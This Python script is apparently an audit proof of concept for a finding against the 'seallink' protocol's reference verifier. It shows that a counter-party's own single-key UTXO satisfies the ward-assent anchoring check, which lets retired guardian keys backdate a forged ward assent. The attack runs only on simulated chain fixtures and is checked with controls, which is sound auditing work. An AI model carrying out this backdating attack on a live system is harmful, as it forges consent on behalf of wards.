#!/usr/bin/env python3
"""
PoC STMT-01 (HIGH) — The mandatory on-chain ward-assent anchoring of SPEC-05 §2.2 item 3 is
satisfied by ANY `contract.assent_output`, including a single-key P2WPKH UTXO owned by the
counter-party. A ward `seallink-assent/1` can therefore be BACKDATED onto a pre-anchored contract
with guardian keys that are no longer authoritative.

Normative text
  * SPEC-05 §2.2 item 3 (spec/SPEC-05-contracts-and-credentials.md:52): "for any anchored contract
    (`anchor_height` present) involving one or more ward parties, each ward party's
    `seallink-assent/1` MUST be cryptographically bound on chain at or before `h_anchor` via EITHER:
    (a) spending the contract's `N-of-N` `P2WSH` `assent_output` inside the confirmed `0x07`
    `contract_anchor_txid` transaction, OR (b) confirming an `OP_RETURN` `0x01`/`0x02` anchor
    committing `content_addr(assent/1)` at height `h_assent <= h_anchor` (`CONTRACT_ASSENT_INVALID`
    if neither is present) — preventing former guardians from backdating a forged ward assent to an
    old `0x07` contract after emancipation or resignation."
  * schemas/contract.schema.json `Contract.assent_output` = `$ref common.schema.json#/$defs/Seal`
    (ANY ScriptPolicy) although its description says "Optional N-of-N P2WSH assent output".

Verifier (tools/seallink_verifier.py `verify_assent`, ward branch, "D14-H08" block l.5753-5767):
    ao = contract_obj["assent_output"]; ao_spk = compile_script_policy(ao["script_policy"])
    if ao_out.script_pubkey_hex == ao_spk.hex() and catx.confirmed_height == anchor_height
       and (ao_out.spent_by_txid == contract_anchor_txid or _tx_spends_outpoint(catx, ao)):
        ward_bound_ok = True
  -> no check that the policy is N-of-N / P2WSH, that any of its keys belongs to a party or to an
     approving guardian, nor that the spend is SIGHASH_ALL. Path (a) proves only that SOMEBODY spent
     SOME output named by the (unsigned, unilaterally draftable) contract document.

Attack (malicious counter-party + former guardian key holders)
  1. While guardians G1/G2 are active (height 749 999) the counter-party anchors `0x07` for a
     contract naming the ward as a party. The anchor tx spends the counter-party's OWN single-key
     UTXO, which the contract names as `assent_output`. `0x07` commits only `contract_id`, so this
     needs nobody's consent and can be done for any number of "sleeper" contracts.
  2. Later both guardians rotate `link.grant` (old keys retired / leaked; equally: resigned,
     roster transition, ward emancipated).
  3. Whoever holds the retired keys signs a ward assent NOW with a backdated `issued_at`.
  4. `verify_assent(anchor_height=749999, ...)` admits: path (a) is "satisfied" by the attacker's
     own UTXO spend, and guardian keys are resolved historically at `h_anchor`.

Controls
  * POSITIVE: honest path (b) — the assent itself anchored by `0x01` before the contract anchor
    admits.
  * NEGATIVE 1: the SAME backdated assent on a contract without `assent_output` (and without a
    `0x01` anchor of the assent) is refused `CONTRACT_ASSENT_INVALID` (the protection works there).
  * NEGATIVE 2: the retired guardian keys are refused for a LIVE (unanchored) assent
    (`WIRE_SIGNATURE`) — i.e. they really are no longer authoritative.

Exit status: 0 iff the backdated assent is admitted while all three controls behave as stated.
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

sys.dont_write_bytecode = True
sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "tools"))

import build_refusal_matrix as rm  # noqa: E402
import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

GEN = rm.GENESIS_MAIN
H_ANCHOR = 749999


def _h(label: str) -> str:
    return rm._h32("stmt01:" + label)


def _kp(label: str) -> dict[str, Any]:
    return rm._kp("stmt01:" + label)


def _activate_slot2(of: dict[str, Any]) -> dict[str, Any]:
    """Activate the 2nd guardian slot of the base origin fixture (same recipe as build_draft14_suite._activate_slot2)."""
    wop = of["origin_bundle"]["origin"]["payload"]
    g2_own, g2_seal = rm._kp("o-g2-own"), _kp("g2-seal")
    g2_pin = {"name": "id/parent-b", "owner_policy": {"kind": "key", "pk": g2_own["comp"]}, "registration": {"txid": rm._h32("g2-reg"), "vout": 0}}
    act_pol = {"kind": "branch", "template": "either_of_2", "keys": sl.canonical_branch_pair(of["_keys"]["disp"]["comp"], g2_seal["comp"])}
    rec_p = {
        "active_policy": act_pol, "active_vout": 0, "activation_mode": "initial", "genesis": GEN,
        "guardian": g2_pin, "issuer": wop["issuer"], "network": "main", "origin_id": of["_origin_id"],
        "prev_outpoint": {"txid": rm._h32("os2-vac"), "vout": 0}, "revision": 1, "slot": 2,
        "term": {"ceiling_height": 1750000, "mode": "calendar", "not_after_unix": of["_maj_unix"]},
        "type": "seallink-guardian/1",
    }
    rec = sl.sign_envelope(rec_p, [of["_keys"]["reg_cred"]["sk"]])
    g_assent = sl.sign_envelope({
        "expires_at": 1795400000, "genesis": GEN, "issued_at": 1795220000, "network": "main",
        "nonce": _h("g2-assent"), "party_id": "slot-2", "party_name": "id/parent-b", "party_role": "guardian",
        "target_id": sl.object_id(rec_p), "target_type": "seallink-guardian/1", "type": "seallink-assent/1",
    }, [of["_keys"]["g2_gr"]["sk"]])
    act_tx = _h("g2-0x12")
    of["chain"]["names"]["id/parent-b"] = sv.make_name_history(
        "id/parent-b", g2_pin["registration"], g2_pin["owner_policy"], {"link": {"grant": of["_keys"]["g2_gr"]["xonly"]}},
        first_height=748000, update_height=748600,
    )
    of["chain"]["txs"][rm._h32("os2-vac")]["outputs"]["0"]["spent_by_txid"] = act_tx
    of["chain"]["txs"][act_tx] = {
        "confirmed_height": 749020, "opreturn_hex": sl.encode_opreturn(0x12, sl.content_addr(rec)).hex(),
        "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(act_pol)}},
    }
    of["origin_bundle"]["guardian_records"].append(rec)
    of["origin_bundle"]["guardian_assents"].append(g_assent)
    of["origin_bundle"]["initial_guardian_disclosures"]["2"] = {"name_pin": g2_pin, "salt_hex": rm._h32("salt-g2")}
    return g2_pin


def main() -> int:
    of = rm._base_origin_fixture()
    g2_pin = _activate_slot2(of)
    g1_pin = of["origin_bundle"]["guardian_records"][0]["payload"]["guardian"]
    keys = of["_keys"]
    now = of["chain"]["now"]
    t_anchor = now - 3600  # confirmed block_time of the 0x07 anchor

    def verifier() -> sv.Tier1Verifier:
        return sv.Tier1Verifier(
            pinned_network="main", pinned_genesis=GEN, operator_min_depth=1,
            trusted_origin_issuer_pins=of["trusted_origin_issuer_pins"], enforce_schemas=True, require_jsonschema=True,
        )

    def ward_assent(contract: dict[str, Any], issued_at: int, sks: list[bytes], nonce: str) -> dict[str, Any]:
        return sl.sign_guardian_envelope(
            {
                "expires_at": issued_at + 86400, "genesis": GEN,
                "guardian_context": {"event_class": "contract_assent", "origin_id": of["_origin_id"], "revision": 1, "ward_name": "id/child-leo"},
                "issued_at": issued_at, "network": "main", "nonce": _h(nonce),
                "party_id": "student-1", "party_name": "id/child-leo", "party_role": "student_ward",
                "target_id": sl.object_id(contract), "target_type": "seallink-contract/1", "type": "seallink-assent/1",
            },
            [
                {"guardian_name": "id/parent-a", "revision": 1, "signers": [sks[0]], "slot": 1},
                {"guardian_name": "id/parent-b", "revision": 1, "signers": [sks[1]], "slot": 2},
            ],
        )

    def run(assent: dict[str, Any], contract: dict[str, Any], chain: dict[str, Any], **kw: Any) -> str:
        res = verifier().verify_assent(assent, contract, of["origin_bundle"], sv.ChainView(copy.deepcopy(chain)), **kw)
        return res.refusal_code or res.verdict

    # --- Step 1: counter-party pre-anchors a contract whose `assent_output` is ITS OWN single-key UTXO
    atk = _kp("counterparty-utxo-key")
    ao_pol = {"kind": "key", "pk": atk["comp"]}            # P2WPKH, 1 key, not a party / guardian key
    ao_tx, anchor_tx = _h("ao-utxo"), _h("0x07-anchor")
    contract_ao = {**copy.deepcopy(of["contract"]), "assent_output": {"script_policy": ao_pol, "txid": ao_tx, "vout": 0}}
    chain = copy.deepcopy(of["chain"])
    chain["txs"][ao_tx] = {"confirmed_height": 749900, "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(ao_pol), "spent_by_txid": anchor_tx}}}
    chain["txs"][anchor_tx] = {
        "block_time": t_anchor, "confirmed_height": H_ANCHOR, "inputs": [sv.make_segwit_input(ao_tx, 0)],
        "opreturn_hex": sl.encode_opreturn(0x07, sl.object_id(contract_ao)).hex(), "outputs": {},
    }

    # --- Step 2: AFTER the anchor both guardians rotate link.grant (old keys retired)
    def rotate(name: str, pin: dict[str, Any], old_x: str, new_x: str, height: int) -> None:
        chain["names"][name] = sv.make_name_history(
            name, pin["registration"], pin["owner_policy"], {"link": {"grant": old_x}}, first_height=748000, update_height=748600,
            extra_updates=[{"txid": _h("rot-" + name), "confirmed_height": height, "value": {"link": {"grant": new_x}}}],
        )

    rotate("id/parent-a", g1_pin, keys["g1_gr"]["xonly"], _kp("g1-new")["xonly"], 750050)
    rotate("id/parent-b", g2_pin, keys["g2_gr"]["xonly"], _kp("g2-new")["xonly"], 750051)
    retired = [keys["g1_gr"]["sk"], keys["g2_gr"]["sk"]]

    # --- Step 3/4: backdated ward assent signed NOW with the retired keys
    backdated = ward_assent(contract_ao, t_anchor - 60, retired, "backdated")
    attack = run(backdated, contract_ao, chain, anchor_height=H_ANCHOR, anchor_time=t_anchor, contract_anchor_txid=anchor_tx)

    # --- NEGATIVE 2: the retired keys are no longer authoritative for a live assent
    live = run(ward_assent(contract_ao, now - 60, retired, "live"), contract_ao, chain)

    # --- NEGATIVE 1: same backdating, contract WITHOUT assent_output and without 0x01 assent anchor
    contract_plain = copy.deepcopy(of["contract"])
    plain_anchor = _h("0x07-plain")
    chain_plain = copy.deepcopy(chain)
    chain_plain["txs"][plain_anchor] = {
        "block_time": t_anchor, "confirmed_height": H_ANCHOR,
        "opreturn_hex": sl.encode_opreturn(0x07, sl.object_id(contract_plain)).hex(), "outputs": {},
    }
    assent_plain = ward_assent(contract_plain, t_anchor - 60, retired, "plain")
    neg1 = run(assent_plain, contract_plain, chain_plain, anchor_height=H_ANCHOR, anchor_time=t_anchor, contract_anchor_txid=plain_anchor)

    # --- POSITIVE: honest path (b): the assent itself is anchored (0x01) before the contract anchor
    assent_anchor = _h("0x01-assent")
    chain_honest = copy.deepcopy(chain_plain)
    chain_honest["txs"][assent_anchor] = {
        "block_time": t_anchor - 30, "confirmed_height": H_ANCHOR - 1,
        "opreturn_hex": sl.encode_opreturn(0x01, sl.content_addr(assent_plain)).hex(), "outputs": {},
    }
    pos = run(assent_plain, contract_plain, chain_honest, anchor_height=H_ANCHOR, anchor_time=t_anchor,
              contract_anchor_txid=plain_anchor, assent_anchor_txid=assent_anchor)

    print("assent_output.script_policy             :", ao_pol["kind"], "(single key, owned by the counter-party)")
    print("guardian link.grant rotated at heights   : 750050 / 750051  (contract anchor at %d)" % H_ANCHOR)
    print(f"POSITIVE  honest 0x01-anchored assent    : {pos:<24} (spec: ADMIT)")
    print(f"NEGATIVE1 no assent_output, no 0x01      : {neg1:<24} (spec: CONTRACT_ASSENT_INVALID)")
    print(f"NEGATIVE2 retired keys, live assent      : {live:<24} (spec: WIRE_SIGNATURE)")
    print(f"ATTACK    backdated assent + own UTXO    : {attack:<24} (spec: CONTRACT_ASSENT_INVALID — not bound on chain by any party/guardian key)")

    ok = pos == "ADMIT" and neg1 == "CONTRACT_ASSENT_INVALID" and live == "WIRE_SIGNATURE" and attack == "ADMIT"
    print("RESULT:", "VULNERABLE — backdated ward assent admitted" if ok else "not reproduced")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
